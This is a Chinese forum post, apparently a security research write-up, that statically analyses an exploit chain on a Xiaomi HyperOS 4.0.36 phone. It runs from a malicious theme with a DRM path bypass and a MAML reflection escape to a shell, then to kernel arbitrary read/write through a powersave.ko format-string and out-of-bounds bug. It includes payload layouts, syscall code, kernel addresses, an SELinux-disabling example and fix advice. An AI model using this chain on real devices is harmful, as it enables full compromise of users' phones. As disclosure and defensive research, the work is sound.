---
title: 【看雪】​从一张主题到内核任意读写：HyperOS 4.0.36（madrid）全链静态分析
source: https://bbs.kanxue.com/thread-293940.htm
source_host: bbs.kanxue.com
clip_date: 2026-12-18T21:45:30+08:00
trace_id: 2ec7b63a-fddb-425a-8115-53b436629edb
content_hash: 407b76925e2a2f4de6e3fb38e6404b6b52a148461505f200957dd8372fc4d4bf
status: synced
tags:
  - 看雪
series: null
feed_source: 看雪·Android安全
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 43a75244-d011-813c-8caf-c03a48e95581
ioc: null
---

> 机型：Xiaomi 18 Pro Max（代号 madrid），HyperOS 4.0.36，Android 17  
> 内核：6.18.21-android17-5-g805aa6adea19-abogki576585092-4k（4K 页，VA_BITS=39）  
> 性质： **静态分析** （固件镜像 + vmlinux + 6.18.21 源码比对），没有在真机上执行。  
> 文中符号地址是链接地址（link-time），运行时需要加 KASLR slide。  
> 口径说明：凡是写“可以 / 不能”的地方，都是静态推演结论，不是实测结果。

## 0\. 前言：这条链长什么样

HyperOS 的锁屏主题是一份 MAML 脚本（ `advance/manifest.xml` 等）。主题管理器允许把第三方主题资源放在外部存储的 `.data` 目录里，再通过界面应用。另一方面，系统里 `powersave.ko` 的 sysfs 节点 `/sys/powersave/limit_buf` 是 `system_app` 这个 SELinux 域可以写的。

两件事接起来是一条完整的链：

```
恶意主题（.mrc/.mrm，放外部 .data）
   │  DRM 检查走 /system 前缀旁路
   ▼
SystemUI 锁屏加载 MAML
   │  <MethodCommand> 反射（4.0.36 黑名单可绕：android.system.Os.execv/execve）
   ▼
system_app（uid 1000）任意 Java / shell 代码
   │  /sys/powersave/limit_buf（SELinux allow，0664 root:system）
   ▼
powersave 的格式串 + parse_limit_buf 越界写
   │  %px 泄漏 → %s 任意读 → 地址链 → work.func 劫持（CFI 兼容）
   ▼
内核任意 8 字节写（顺带一条 bpf 任意读的路线还没做到底）
```

下面按这个顺序把每一段拆开。每一段末尾都标了“证据在哪 / 哪些没闭合”。

* * *

## 1\. 环境与前提

-   设备：Xiaomi 18 Pro Max，代号 madrid；系统 HyperOS 4.0.36（2026-12 构建）。
-   内核： `6.18.21-android17-5-g805aa6adea19-abogki576585092-4k` ，2026-09-23 构建，clang 22.0.1，4K 页， `CONFIG_ARM64_VA_BITS=39` 。
-   从 vmlinux 内嵌 IKCONFIG 读到的相关加固项：

| 配置  | 值   |
| --- | --- |
| CFI | `CONFIG_CFI=y` + `CFI_ICALL_NORMALIZE_INTEGERS=y` |
| 指针认证 | `CONFIG_ARM64_PTR_AUTH_KERNEL=y` 、 `ARM64_BTI_KERNEL=y` |
| 崩溃  | `CONFIG_PANIC_ON_OOPS=y` |
| 链表  | `CONFIG_LIST_HARDENED=y` + `CONFIG_BUG_ON_DATA_CORRUPTION=y` |
| SLUB | `SLAB_FREELIST_RANDOM=y` 、 `SLAB_FREELIST_HARDENED=y` 、 `INIT_ON_ALLOC_DEFAULT_ON=y` |
| 栈   | `VMAP_STACK=y` |
| umh | `CONFIG_STATIC_USERMODEHELPER=y` 、 `STATIC_USERMODEHELPER_PATH=""` |
| 其它  | `RANDOM_KMALLOC_CACHES` 未开；KASAN 编了 `KASAN_HW_TAGS` ，但 vendor_boot bootconfig 里是 `kasan=off` |

-   攻击者前提：能写 `/storage/emulated/0/Android/data/com.android.thememanager/files/MIUI/theme/.data/` 。shell 或 Shizuku 权限就够（下面说的 ThemeKit 就是这么走的）。

* * *

## 2\. 第一段：主题投递

### 2.1 要写哪些文件

对照 ThemeKit 2.26.9 的实际实现（dex 反编译），投递是两组文件：

-   `*.mrc` ：从一个 `.mtz` 里把 `lockscreen` 这个 entry 原样拷成 `<root>/content/lockstyle/<localId>.mrc` ，不是新造 zip。
-   `*.mrm` ：JSON，关键字段是 `contentPath` 、 `metaPath` 、 `isThirdParties` 。

```swift
<root> = /storage/emulated/0/Android/data/com.android.thememanager/files/MIUI/theme/.data/

contentPath = "/system/../storage/emulated/0/Android/data/com.android.thememanager/files/MIUI/theme/.data/content/theme/<localId>.mrc"
metaPath    = "/storage/emulated/0/Android/data/com.android.thememanager/files/MIUI/theme/.data/meta/theme/<localId>.mrm"
isThirdParties = true
```

`contentPath` 故意写成 `/system/../storage/...`，为的是过下面那句 DRM 检查。

### 2.2 怎么触发应用

有两条：

-   `ThemeDetailActivity` 是 exported，带 `ViewLocalResource://view.local.resource#…` 的 intent-filter， `yqrt()` 处理 APPLY 事件。整个类里没有 `checkCallingUid` 之类的调用方校验。
-   ThemeKit 用的是 UI 自动化： `uiautomator dump` 找 `com.android.thememanager:id/operation_btn_apply` 的 bounds，然后 `input tap` 一下。

### 2.3 DRM 检查为什么能过

`DrmService` （smali 73-96 行）里是这么一句：

```
File(getContentPath()).getAbsolutePath().startsWith("/system")
```

`getAbsolutePath()` 只拼当前目录，不会把 `..` 解析掉。 `contentPath` 是 `/system/../storage/...`，字符串前缀就是 `/system` ，于是返回 `DRM_SUCCESS` 。

### 2.4 4.0.36 的兼容核对

| 依赖点 | 4.0.36 状态 | 证据  |
| --- | --- | --- |
| 外部 `.data` 根 | 保留（ `Utils.n7h()` =getExternalFilesDir("MIUI")） | ResourceContext 拼 `theme/.data/{content,meta}/<code>/` |
| `ResourceResolver.getContentPath()` | 保留  | smali 1400-1430： `<contentFolder><localId>.mrc` |
| DRM `/system` 前缀旁路 | 保留  | `DrmService.smali` 73-96 |
| `ViewLocalResource` 入口 | 保留  | `ThemeDetailActivity` exported + intent-filter（manifest 254-269） |
| `ApplyThemeTask` | 与 2.0.6 同构 | 4.0.36 `f7l8()` (4226) ↔ 2.0.6 `g()` (5377) |
| `ModuleApplyUtils` （读 lockscreen zip） | 两版完全相同（只读） | smali 47-64 |

另外 DRM 校验（ `ApplyValidateThemeTask` ）是在主题应用（ `ApplyThemeTask` ）之后才跑，存在“文件先落地、校验再失败”的窗口。

### 2.5 点了应用之后发生什么

SystemUI 的锁屏是通过 `ThemeResourcesSystem.getAwesomeLockscreenFileStream("manifest.xml")` 去读主题包里的 `advance/manifest.xml` ，然后 `ScreenElementRoot.load()` 。 `ThemeResources` 的 `THEME_PATHS` 包含 `/data/system/theme/` 。

### 2.6 这一段没闭合的地方

-   真正把 lockscreen 写进 `/data/system/theme/lockscreen` 的代码没定位到。两版的 ThemeManager Java 层都没有这段运行时写入代码；2.0.6 真机上确实能看到文件落地（2,047,078 字节）。4.0.36 没实测。
-   4.0.36 的按钮 id `operation_btn_apply` 会不会变，是运行时的事。

* * *

## 3\. 第二段：MAML → system_app 代码执行

### 3.1 <MethodCommand>

MAML 的 `<MethodCommand class="类" method="方法" params="参数" paramTypes="类型">` 会被翻译成反射调用：

```
BaseMethodCommand.init()   →  Class.forName(class) / getMethod(method, paramTypes)
MethodCommand.doPerform()  →  mMethod.invoke(target, mParamValues)
```

参数是 MAML 表达式， `paramTypes` 是类名数组。2.0.6 上这里没有任何类名/方法白名单。

### 3.2 4.0.36 加了黑名单

4.0.36 在 `BaseMethodCommand` 里加了 4 个方法和 2 个静态数组（ThemeManager 的 `classes2.dex` 和 SystemUI 的 `classes3.dex` 两处 MAML 库改得一样）：

-   `DENIED_REFLECTION_CLASSES` （12 项，精确匹配）： `android.os.Process` 、 `android.app.ActivityThread` 、 `java.lang.Runtime` 、 `java.lang.ProcessBuilder` 、 `java.lang.Process` 、 `java.lang.System` 、 `java.lang.Class` 、 `java.lang.ClassLoader` 、 `java.lang.Thread` 、 `dalvik.system.DexClassLoader` 、 `dalvik.system.PathClassLoader` 、 `android.os.ServiceManager` 。
-   `DENIED_REFLECTION_PACKAGE_PREFIXES` （6 项， `startsWith` ）： `javax.crypto.`、 `sun.misc.`、 `java.lang.reflect.`、 `java.io.`、 `java.nio.file.`、 `java.net.`。

执行点有三处：

-   `BaseMethodCommand.init()` ：参数类型命中 → 清空 `mParams/mParamTypes/mParamObjVars` ；类名命中 → `mTargetClass=null` ，不再 `Class.forName` 。
-   `MethodCommand.loadMethod()` ： `isReflectionAccessDenied()` 再查一遍，命中直接 return。
-   `FieldCommand` 同样按目标对象运行期类来查。

原先的 PoC（Runtime / ProcessBuilder / ServiceManager / ActivityThread）在 4.0.36 上全被拦了。这只是黑名单，不是白名单。

### 3.3 绕过：android.system.Os.execv/execve

-   类名 `android.system.Os` 不在 12 个里，包前缀 `android.system.` 不在 6 个里；
-   参数是 `String` / `String[]` ，也不在参数类型检查里（查的是 `java.io.*` 那些前缀）。

hiddenapi 方面： `android.system.Os` 不在 framework.jar，在 `system/apex/com.android.art.capex → apex_payload.img → /javalib/core-libart.jar` 的 `classes.dex` 里。这张 dex 的内建 hiddenapi 表里， `execv` / `execve` 的标记是 `kSdk(public)` （raw 值 48，低 4 位为 0），普通 app 能直接调。

数组参数也能传：MAML 的 `VariableElement` 支持 `type="string[]"` 加 `size` ， `Variables.createArray` 走 `Array.newInstance` ， `prepareParams` 通过 `ObjVar` 塞进 `mParamValues` 。

所以一条 command 就够：

```toml
class="android.system.Os" method="execv"
paramTypes="java.lang.String,java.lang.String[]"
params="/system/bin/sh,new String[]{</str>sh</str>,</str>-c</str>,</str>…</str>}"
```

（上面是示意，具体 MAML 语法按下发版本写。）

### 3.4 SELinux 那一关

`plat_sepolicy.cil:13237` ：

```
allow base_typeattr_274 shell_exec (file (execute execute_no_trans))
```

`base_typeattr_274` 是 appdomain 去掉 ephemeral/sdk_sandbox/pcc， `system_app` 属于 appdomain。而 `type_transition → shell` 一条都没有命中，所以 exec 完还留在 `system_app` ，uid 1000。

结论： **SystemUI 进程里能跑任意 Java，等价于 uid 1000 的 system_app**。

（另一条 system_app → root shell 的路线是 CIT WiFi 工厂 HAL 的命令注入，但落点域 `hal_cit_wifi_sub` 只有 23 条 allow，没有 chr_file、没有 block_device、没有 dac_override，是个笼子，本文不用它。）

* * *

## 4\. 第三段：/sys/powersave/limit_buf 的两个 bug

### 4.1 节点

-   路径： `/sys/powersave/limit_buf` ，权限 0664，root:system。
-   `limit_buf_attr.mode = 0x1b4` （0664），没有 `SYSFS_PREALLOC` （0x1000）位，所以 kernfs 的写缓冲走 `kmalloc(count+1)` ，不是预分配的。
-   SELinux：system_app 有写权限（ `system_ext_sepolicy.cil:8349` 的 allow）。
-   驱动是 `powersave.ko` ， `init_ps_core` 里 `kobject_create_and_add("powersave", NULL)` + `sysfs_create_groups(kobj, attr_groups)` 。

### 4.2 第一个 bug：格式串

`limit_buf_store` （模块.text+0x38）：

```
x0=limit_buf(.bss+4), w1=0x80, x2=buf, x3=count
bl snprintf                ; snprintf(limit_buf, 128, buf)  ← buf 是用户输入，当格式串
...
mov x0, x20 (buf); mov x1, x19 (count)
bl limit_buf_update        ; 注意：传进去的是输入 buf，不是 snprintf 的输出
```

`limit_buf_show` （.text+4）也有一处： `snprintf(buf, 0x80, limit_buf)` ，读的时候把 limit_buf 当格式串。这一句后面会带来副作用（§5.4）。

### 4.3 第二个 bug：parse_limit_buf 的越界 dword 写

`limit_buf_update` （.text+0x5ac）是这么回事：

```
obj = kmalloc(72)        ; __kmalloc_cache_noprof(kmalloc_caches[0][1], 0x820, 0x48)
*(u32*)obj = 1           ; type
parse_limit_buf(obj+8, buf)
if (policy_workqueue)
    queue_work_on(0x20, policy_workqueue, work = obj + 0x28)
        ; work.data=0xfffffffe00000, entry 自环, work.func=on_policy_update
else kfree(obj)
```

`parse_limit_buf` （.text+0x45c）先往 `obj+8 .. obj+0x27` 写 8 个 0x64，然后循环找 `buf` 里的 `"cpu"` ：

```
命中后第 3 个字节 = idx（原始字节，1..255）
跳过空格，再解析十进制
addr = obj - 0xB8 + idx*4
val  = idx > 0x37 ? 100 : 解出来的十进制（无数字则 0，32 位回绕）
*(u32*)addr = val
```

窗口是：

-   `idx 0x00–0x37` ：任意 32 位值，写到 `obj-0xB8 .. obj+0x24` 。
-   `idx 0x38–0xFF` ：固定 100，写到 `obj+0x28 .. obj+0x344` 。

`obj` 在 kmalloc-96（因为大小 72）。 `prev = obj-0x60` 、 `prev2 = obj-0xC0` 是同一个 slab 相邻的两个槽：

-   `idx 0x16–0x2D` 能覆盖 `prev+0x00 .. prev+0x5C` 整槽（含 `prev` 的 work 结构）；
-   `idx 0x0E–0x15` 覆盖 `prev2+0x40 .. prev2+0x5C` 。

`policy_workqueue = alloc_workqueue(fmt, 0x2001a, 1)` ，0x2001a = `WQ_UNBOUND | WQ_MEM_RECLAIM | WQ_HIGHPRI | __WQ_ORDERED` ，max_active=1，串行。worker 跑的 `on_policy_update` （.text+0x68c）按 `obj+0` 的 type 走，type=1 那条最后 `kfree(obj)` 。

token 的语法就是 `"cpu" + idx字节 + 空格 + 十进制` ，可以连着写：

```
cpu\x18 123cpu\x19 0
```

* * *

## 5\. 读原语一：%px 栈泄漏

### 5.1 从 snprintf 的 varargs 说起

`limit_buf_store` 里那句 `snprintf(limit_buf, 0x80, buf)` 的格式串是我们控制的，它后面本来没有可变参数——但 vsnprintf 不会知道。

自己喂一个 `"%.0s"*k + "%px"` ， `%px` 就会按顺序吃第 k 个 vararg：

-   #0..#4 = 寄存器 x3..x7（x3 是 count，x4..x7 是 kernfs 调用 store 时留下的残值）
-   #5 起 = 栈上的东西

arm64 的调用链和帧长（一个函数一个函数对 prologue 的 `sub sp` 数出来的）：

| 函数  | 帧   |
| --- | --- |
| limit_buf_store | 48  |
| sysfs_kf_write | 64  |
| kernfs_fop_write_iter | 80  |
| vfs_write | 0xb0 |
| ksys_write | 0x50 |
| \__arm64_sys_write | 16  |
| invoke_syscall | 32  |
| el0_svc_common | 48  |
| do_el0_svc | 16  |
| el0_svc | 32  |
| el0t_64_sync_handler | 16  |

合计 **608** 字节。608/8 = 76，5 + 76 = 81 ⇒ pt_regs.regs\[0\] 正好是 vararg **#81**。

实际用到的槽：

| #   | 内容  | 用途  |
| --- | --- | --- |
| 5   | sysfs_kf_write 的 fp | 栈地址 |
| **6** | 保存的 x30（**PAC 签名**，strip 后 0xffffffc0805935c8 = sysfs_kf_write+0x98） | **KASLR slide** |
| **7** | **of** （kernfs_open_file\*） | 地址链起点 |
| 9   | buf（kernfs 写缓冲） | count 64..95 时就是 kmalloc-96 槽 → 后面拿 A |
| 10  | count |     |
| 11..18 | sysfs_kf_write 的栈帧（fp、x30、iter、len、buf、iocb、of …） |     |
| 19..28 | kernfs_fop_write_iter 的栈帧 |     |
| **27** | **current task_struct** |     |
| **81..** | pt_regs.regs\[0..\]（regs\[3\] = #84） | %s 的指针载体 |

前一轮踩过一个坑，记在这里： `sysfs_kf_write` 里 `str x23,[sp,#16]` 是 **入口** 保存，那会儿 x23 是 kernfs 传进来的 iov_iter 指针，不是后来赋的 `ops->store` 。所以栈上没有模块 text 指针，靠 %px 直取模块基址不成立。模块地址是后来走 §6 的 `kn->priv` 拿的。

### 5.2 PAC

栈上保存的 x30 是 `paciasp` 签过名的，高 25 位是 PAC 值。 `vabits_actual=39` ， `ptrauth_kernel_pac_mask()` 是 bits 63..39。

解码：

```
v &= (1ULL << 39) - 1;
if (v & (1ULL << 38))
    v |= ~((1ULL << 39) - 1);
```

x29 / of / buf 这些普通数据指针不签名。

### 5.3 %.0s 和 pt_regs：%s 任意读

内核 `lib/vsprintf.c` 里， `%.0s` 的 precision 是 0：

-   `string()` 先 `check_pointer` ：指针合法（≥PAGE_SIZE、不是 IS_ERR）就走 `string_nocheck()` ， `while (lim--)` 的 lim 是 0，一次都不进，0 字节输出；
-   指针不合法走 `error_string()` ，它只在 precision == -1 时才把 precision 改成 16；我们的 precision 是 0， `string_nocheck` 的 lim 还是 0，一样 0 输出。

所以 `%.0s` 是“吃掉一个 vararg，什么都不输出”的静默跳过。 `FORMAT_STATE_STR` 分支每次都无条件 `va_arg` ，所以 `"%.0s"*84 + "%.8s"` 里， `%s` 吃到的是 #84，即 **pt_regs.regs\[3\]**。

regs\[3\] 对应 syscall 入口时的 x3。普通 `write()` 只有 3 个参数，x3 是自由寄存器——用内联 asm 直接下 `svc #0` 把它设成任意 64 位值：

```cpp
register long r0 asm("x0") = fd;
register const void *r1 asm("x1") = fmt;
register size_t r2 asm("x2") = 340;
register unsigned long long r3 asm("x3") = addr;
register long r8 asm("x8") = 64;            /* __NR_write */
asm volatile("svc #0" : "+r"(r0) : "r"(r1),"r"(r2),"r"(r3),"r"(r8) : "memory");
```

`%s` 就去读 `addr` （最多 8 字节，因为用了 `%.8s` ），输出落进 limit_buf，再 `read()` 回来。

### 5.4 限制和副作用

-   `%s` 在 vsnprintf 里没有 fault handler，地址没映射就直接 oops。这机器 `PANIC_ON_OOPS=y` ，读错就重启。只读已知映射的地址。
-   读回走 `limit_buf_show` ： `snprintf(buf, 128, limit_buf)` ，limit_buf 又被当成格式串。读回来的 8 个字节里如果出现 `%` （0x25），就会二次格式化。用 `%.8s` 把长度压到 8 字节，概率约 3%。
-   一次 `%s` 最多能读 100 来字节；要读两处就要用 regs\[3\]、regs\[4\] 两个指针（x4 也能用 raw svc 设）。
-   每次 `%s` 读都要靠一次 `write()` 触发，而这次 write 的 `limit_buf_update` 还会再分配一个 obj 并排队（§8 会讲到这点的后果）。

* * *

## 6\. 地址链：从 of 到 limit_buf

%px 拿到 `of` （kernfs_open_file\*）之后，剩下全用 `%s` 读（读 8 字节）：

```toml
of        = %px #7
kn        = *(u64*)(of + 0x00)        // kernfs_open_file.kn
attr      = *(u64*)(kn + 0x68)        // kernfs_node.priv = limit_buf_attr
limit_buf = attr - 0xe4
show      = *(u64*)(attr + 0x10)      // kobj_attribute.show  = limit_buf_show
store     = *(u64*)(attr + 0x18)      // kobj_attribute.store = limit_buf_store
wq        = *(u64*)(limit_buf + 0x94) // policy_workqueue
```

`kobj_attribute` 的布局是 `{struct attribute attr{name, mode}; show; store}` ，所以 show 在 +0x10、store 在 +0x18。

**0xe4 是哪来的**：6.18 的 `__layout_sections` 把 core 节按 flag 分组排。这个模块：

```
__jump_table        @ DATA + 0x00   (0x70)
.bss                @ DATA + 0x70   (0xa0)
.data               @ DATA + 0x110  (0xa0)
.codetag.alloc_tags @ DATA + 0x1b0
...
```

readelf 里 `limit_buf_attr` 在 `.data+0x48` ， `limit_buf` 在 `.bss+4` ：

```
attr      = DATA + 0x110 + 0x48 = DATA + 0x158
limit_buf = DATA + 0x70  + 0x04 = DATA + 0x74
差        = 0xe4
```

有个细节：6.18 用 execmem 给模块内存分配， `MOD_TEXT` 和 `MOD_DATA` 是各自 `__vmalloc_node_range` 独立分配的（各带一个 guard page），不再是以前那种连续大块。所以从模块 text 地址推不出 data 地址——这是必须走 `kn->priv` 的原因。

`attr+0x10` 读出来的 show 应等于模块 text+4；不相等说明读错了。这条可以当自检。

* * *

## 7\. 写原语：work.func 劫持与 CFI

### 7.1 对象生命周期

一次 write 的 `limit_buf_update` 会：

1.  `kmalloc(72)` → `obj` （kmalloc-96）；
2.  `parse_limit_buf` 越界写；
3.  `queue_work_on(..., work = obj+0x28, func = on_policy_update)` 把 obj 挂进队列；
4.  worker 里面 `on_policy_update` 跑完 → `kfree(obj)` 。

队列（ordered，max_active=1）里排着的 obj 就是“pending work”： `work.func` 在 `obj+0x40` ， `work.entry` 在 `obj+0x30/0x38` 。

`parse` 的窗口能覆盖 `prev = obj-0x60` 整个槽。如果 prev 刚好是一个还没被 worker 处理的 pending work，改它的 `work.func` 就能让 worker 调一个我们选的函数。

### 7.2 CFI：三个哈希

workqueue 调用 `work->func(work)` 前有 KCFI 检查：

```
ldur w16, [x8, #-4]
movk w17, #0x748c
movk w17, #0xa607, lsl #16
cmp  w16, w17
```

期望哈希 **0xa607748c**。这个值在 vmlinux `.text` 里出现 446 次，全是函数入口。 `work.func` 选这 446 个之一就能过。

我们用的两个：

-   `async_run_entry_fn` （0xffffffc080135a30）——入口也是 0xa607748c。
-   `bpf_wq_work` （0xffffffc080313050）——入口也是。

### 7.3 async 路线：async_run_entry_fn → bgpio_write64

`async_run_entry_fn(work)` 的反汇编：

```
x21 = x0                            ; W = work
x20 = x0 - 0x20                     ; entry = W - 0x20
...
ldp  x8, x0, [x21, #40]             ; x8 = [W+0x28] = func, x0 = [W+0x30] = data
ldr  x1, [x21, #32]                 ; x1 = [W+0x20] = cookie
CFI 0xa5ca5445 → blr x8             ; func(data, cookie)
...
list_del_init(entry+0)              ; domain_list
list_del_init(entry+0x10)           ; global_list
kfree(entry)                        ; entry = W-0x20
```

里面那句 `blr x8` 的 CFI 期望哈希 **0xa5ca5445** （77 个目标）。里头有 `bgpio_write64` （0xffffffc080979854）：

```
mov x8, x0        ; a
mov x0, x1        ; b
mov x1, x8        ; a
bl  writeq        ; writeq(x0=b, x1=a)
```

`writeq` 是 `str x0, [x1]` 。合起来就是 **`*(u64*)a = b`**。

代入 async 的参数（x0 = entry->data = \[W+0x30\]，x1 = entry->cookie = \[W+0x20\]）：

-   **写地址 = \[W+0x30\] = prev+0x58**
-   **写值 = \[W+0x20\] = prev+0x48**

`W = prev + 0x28` ， `entry = W - 0x20 = prev + 8 = A - 0x58` 。parse 的 idx 换算是 `idx = 0x16 + k/4` （k 是 prev 内的偏移）：

| prev+k | 字段  | 写入值 | parse idx（低/高） |
| --- | --- | --- | --- |
| 0x08 | entry.domain.next | entry（A−0x58） | 0x18 / 0x19 |
| 0x10 | entry.domain.prev | entry | 0x1A / 0x1B |
| 0x18 | entry.global.next | entry+0x10（A−0x48） | 0x1C / 0x1D |
| 0x20 | entry.global.prev | entry+0x10 | 0x1E / 0x1F |
| 0x28 | work.data | **不动** | 跳过 0x20 / 0x21 |
| 0x30 | work.entry | **不动** | 跳过 0x22..0x25 |
| 0x40 | work.func | async_run_entry_fn | 0x26 / 0x27 |
| 0x48 | entry.cookie（写值） | val | 0x28 / 0x29 |
| 0x50 | entry.func | bgpio_write64 | 0x2A / 0x2B |
| 0x58 | entry.data（写地址） | addr | 0x2C / 0x2D |

两个 list 的 next/prev 必须都指向自己（entry）。原因： `list_del_init` 前会走 `__list_del_entry_valid_or_report` ，检查 `prev->next == entry` 、 `next->prev == entry` ；失败进 `CHECK_DATA_CORRUPTION` ，这机器 `BUG_ON_DATA_CORRUPTION=y` ，直接 `BUG()` → panic（PANIC_ON_OOPS）。

回调之后 `kfree(entry)` ，entry 是 `A-0x58` ，不是对象首地址。这个内指针 free 会弄脏 kmalloc-96 的 freelist（后面 §10 讲）。

### 7.4 bpf 路线：bpf_wq_work

另一条读路线的原型：

```
x0 = [W-0x48]      ; 函数第一个参数
x2 = [W-0x30]
fn = [W-0x38]
w9 = [x0+0x3c]; K = align8(w9); x1 = x2 - K
fn(x0, x1, x2, 0, 0)         ; CFI 0x75212c61，274 个 bpf helper
```

选 `bpf_probe_read_kernel(dst=x0, size=(u32)x1, src=x2)` 就是任意内核读，dst 取 limit_buf 就能经 show 读回来。

有一个坑：x0 那个槽是 `W-0x48` ，落在 `prev2+0x40` ，也就是 prev2 的 `work.func` 同一个 8 字节。prev2 如果还是 pending work，它的 func 被写成 x0 值之后 CFI 过不了。要 prev2 不在队列里才行。这条没做到底，先记着。

### 7.5 其它试过没用的

-   `work_for_cpu_fn` ： `fn(arg)` 二级跳板，CFI 0x887b8c3b。全 vmlinux 只有 3 个目标（ `__cpu_down_maps_locked` 、 `tmigr_trigger_active` 、 `iomap_dio_deferred_complete` ），没什么可用的。
-   `call_usermodehelper_exec_work` ：CFI 也能过，但 `CONFIG_STATIC_USERMODEHELPER=y` 把内核 umh 的 path 清空了；直接调 exec_work 还要过 SELinux bprm 的 4 个 transition（只有 init/snapuserd/mcd/micd）和 argv 的坎，没有继续。

* * *

## 8\. 新对象地址 A：#9 泄漏加 LIFO

要写自环，就得知道这一次 `limit_buf_update` 分配的 obj 地址 `A` 。

先踩一个坑：每次 `%s` 读也得靠一次 write，而那次 write 的 `limit_buf_update` 自己会 `kmalloc(72)` 吃一个 kmalloc-96 槽——你“读 freelist 头”的那次刚好就是这个槽。所以“先读 freelist 再算下一笔 A”走不通。

最后的做法：

1.  发一笔 **count=72** 的普通写，payload 是格式串： `"%.0s"*9 + "%px "` 再补 `A` 到 72 字节。
2.  kernfs 写缓冲 `kmalloc(73)` 落 kmalloc-96，它的地址就是 vararg **#9** （ `%px` 读 #9）。
3.  同一次 write 里 `limit_buf_update` 的 `kmalloc(72)` 拿走下一个槽；write 返回前 kernfs 那句 `kfree(buf)` 把 H 还回本 CPU 的 freelist 头（LIFO）。
4.  紧接的 hack write：payload 两百多字节，kernfs 缓冲落 kmalloc-256，不碰 96； `limit_buf_update` 的 `kmalloc(72)` 正好拿到 H。 **A = H**。

payload 长度要避开 64..95（不然 kernfs 缓冲又回到 kmalloc-96）。样例 payload 227 字节，长度 228 → kmalloc-256，没问题。

（另外把 freelist 的读法也顺手记一下： `kmalloc_caches[0][1]` （0xffffffc081a06418+8）、 `__per_cpu_offset[cpu]` （0xffffffc08266c360）、 `kmem_cache_cpu.freelist@0x0` ；链节在 `object + s->offset` ， `s->offset = ALIGN_DOWN(96/2,8) = 0x30` ，用 `v ^ s->random ^ swab(addr)` 解码。只是最后没用上。）

* * *

## 9\. 整条链的步骤

把上面的东西按顺序串起来（ `exploit.c` 的骨架就是这么写的）：

1.  绑到一个 CPU（ `sched_setaffinity` ）， `open("/sys/powersave/limit_buf", O_RDWR)` 。
2.  `"%.0s"*6 + "%px"` 读 #6 → strip PAC → `slide = val - 0xffffffc0805935c8` 。
3.  `"%.0s"*7 + "%px"` 读 #7 → `of` 。
4.  一串 `%s` 读：#7 的 of → `kn` （of+0）→ `attr` （kn+0x68）→ `limit_buf = attr-0xe4` ； `attr+0x10` 取 show 自检； `limit_buf+0x94` 取 wq。
5.  选目标。示例是用 `selinux_state` （0xffffffc082918630+slide，结构是 `enforcing@0、initialized@1、policycap@2` ）：写 `0x100` ，字节为 `00 01 00` ， `enforcing=0` 而 `initialized=1` 保留。
6.  循环（最多试几十次）：

-   `A = leak_and_get_a()` （§8 的 count=72 写， `%px` 读 #9）；
-   `build_async_payload(A, slide, t_addr, t_val)` ：16 个 token，约 227 字节；
-   检查长度不在 64..95；
-   `write(fd, payload, n)` ；
-   `usleep(20ms)` 等 worker；
-   读 `/sys/fs/selinux/enforce` 验证（读文件，不经过 limit_buf；0 就是成功）。

8.  成功以后就拿到了 8 字节任意写；再往后（比如写 `devinfo` / `toolsfv` 接 ABL 解锁链）是另外的题目。

payload 的样子（节选）：

```html
cpu\x18 305419784cpu\x19 4294967183cpu\x1a 305419784cpu\x1b 4294967183
cpu\x1c 305419780cpu\x1d 4294967183cpu\x1e 305419780cpu\x1f 4294967183
cpu\x26 <async_lo>cpu\x27 <async_hi>
cpu\x28 <val_lo>cpu\x29 <val_hi>
cpu\x2a <bgpio_lo>cpu\x2b <bgpio_hi>
cpu\x2c <addr_lo>cpu\x2d <addr_hi>
```

样例（A=0xffffff8f12345660、slide=0）里，模拟 parse 之后这 16 个 dword 全落对， `work.data/work.entry` 六个 dword 没被碰过。

* * *

## 10\. 边界、风险和没验证的事

静态推演的边界要讲清楚，不然容易当成真机结论：

1.  **整条链没有真机执行过。** 每一处地址/偏移都对着 vmlinux、模块反汇编和 6.18.21 源码核过，但静态对得上不等于运行结果。
2.  **盲写**：发 payload 之前做不了“A−0x60 是不是 pending work”的检查（任何一次 `%s` 读都会把 freelist 头吃掉）。所以 payload 有可能写进一个不相干的槽里。要提高命中率，只能先大量写、把队列和 slab 填满，再动手；不中就有损坏邻居对象的风险。
3.  **成功后的 freelist 污染**： `kfree(entry=A-0x58)` 是内指针 free，会把 kmalloc-96 的 freelist 弄乱，之后系统可能很快不稳。真要用的话，成功一下就立刻用。
4.  **`%s` 读回的二次格式化**：读到的 8 个字节里如果有 `%` ，show 时会被二次格式化（约 3%）。
5.  **读错地址 = panic** （PANIC_ON_OOPS=y）。
6.  **竞态**：从 leak #9 到 hack write 之间，如果本 CPU 上出现别的 kmalloc-96 分配（中断之类），A 就错位。
7.  **依赖前轮的静态结论**：SELinux 的 allow、sysfs 权限 0664、system_app 上下文，都没在真机上复看。
8.  **6.18 模块布局** 是按 6.18.21 源码重算的；厂商如果打过补丁要复查。
9.  MAML 段没闭合的两件事： `/data/system/theme/lockscreen` 的写入者没找到；4.0.36 没实测。

* * *

## 11\. 修复方向

-   `limit_buf_store` ： `snprintf(limit_buf, 0x80, "%s", buf)` 。同时 `limit_buf_show` 那句 `snprintf(buf, 0x80, limit_buf)` 也应该改成 `"%s"` 。
-   `parse_limit_buf` ： `idx` 是老实的无符号字节时也一样要限范围，别拿它直接 `obj-0xB8+idx*4` ；现在的窗口实际上是往任意方向越界。
-   ThemeManager 的 DRM 前缀判断： `getAbsolutePath()` 之后再 `getCanonicalPath()` ，别被 `/system/../` 这种路径骗过；外部 `.data` 也让第三方主题不要随便指。
-   MAML：黑名单不算修复， `MethodCommand` 应该做白名单，或者直接关掉反射类命令。

（内核侧这轮里 CFI、PAC、LIST_HARDENED + BUG_ON_DATA_CORRUPTION 都确实起效了：CFI 让“随手改个 func 指针”行不通，LIST_HARDENED 逼着要把两个 list 自环。）

* * *

## 12\. 附

关键链接地址（运行时 +slide）：sysfs_kf_write 0xffffffc080593530、async_run_entry_fn 0xffffffc080135a30、bgpio_write64 0xffffffc080979854、bpf_wq_work 0xffffffc080313050、kmalloc_caches 0xffffffc081a06418、\__per_cpu_offset 0xffffffc08266c360、selinux_state 0xffffffc082918630。

小米于17号更新了4.0.100，我认为是对新cve的fix，可能修补这条链，但我对此报告内容不变，因为这份报告看的是4.0.36。
